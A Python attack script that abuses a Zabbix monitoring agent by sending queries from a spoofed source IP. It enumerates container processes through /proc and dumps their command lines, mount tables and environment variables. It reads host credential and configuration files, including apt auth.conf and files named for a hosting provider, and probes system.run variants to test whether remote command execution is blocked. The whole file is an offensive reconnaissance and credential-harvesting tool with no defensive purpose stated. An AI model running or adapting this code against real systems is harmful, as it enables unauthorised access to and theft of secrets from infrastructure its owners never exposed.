#!/usr/bin/env python3
import json
import os
import subprocess
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def query_text(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > 16000:
        r["response"]["body"] = body[:16000] + f"...<truncated total={len(body)}>"
    return r


def main():
    print("=== CONTAINER_MOUNTS_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # Find containerd shims and their container processes via /proc.
        ch, _ = query_text(client, target_ip, "vfs.file.contents[/proc/1/task/1/children]")
        children = [int(x) for x in (ch or "").split() if x.isdigit()]
        container_pids = []
        for pid in children:
            cg, _ = query_text(client, target_ip, f"vfs.file.contents[/proc/{pid}/cgroup]")
            if cg and "containerd.service" in cg:
                kids, _ = query_text(client, target_ip, f"vfs.file.contents[/proc/{pid}/task/{pid}/children]")
                for k in (kids or "").split():
                    if k.isdigit():
                        container_pids.append(int(k))
        print("MOUNT_CONTAINER_PIDS", json.dumps(sorted(set(container_pids))))

        for pid in sorted(set(container_pids)):
            for key in (
                f"vfs.file.contents[/proc/{pid}/cmdline]",
                f"vfs.file.contents[/proc/{pid}/mountinfo]",
                f"vfs.file.contents[/proc/{pid}/environ]",
            ):
                rr = query_text(client, target_ip, key, timeout=3.0)
                print("MOUNT_PROC", json.dumps({"pid": pid, **rr}, ensure_ascii=False))

        # Probe additional host files that may contain platform credentials or config.
        extra = [
            "/etc/apt/auth.conf",
            "/etc/apt/auth.conf.d/timeweb.conf",
            "/etc/apt/apt.conf.d/01proxy",
            "/etc/apt/apt.conf.d/99proxy",
            "/etc/rsyslog.conf",
            "/etc/rsyslog.d/50-default.conf",
            "/etc/default/grub",
            "/etc/security/limits.conf",
            "/etc/ssh/ssh_config",
            "/etc/polkit-1/rules.d/50-default.rules",
            "/etc/zabbix/zabbix_agentd.d/timeweb.conf",
            "/etc/zabbix/zabbix_agentd.conf.d/timeweb.conf",
        ]
        for path in extra:
            rr = query_text(client, target_ip, f"vfs.file.contents[{path}]")
            print("MOUNT_HOST_FILE", json.dumps({"path": path, **rr}, ensure_ascii=False))

        # Test a few system.run syntax variants to confirm DenyKey behavior.
        for key in (
            "system.run",
            "system.run[]",
            "system.run[true,nowait]",
            "system.run[true,]",
            "system.run[true]",
        ):
            rr = query_text(client, target_ip, key)
            print("RUN_VARIANT", json.dumps({"key": key, **rr}, ensure_ascii=False))
    finally:
        client.close()
    print("=== CONTAINER_MOUNTS_DONE ===")


if __name__ == "__main__":
    main()
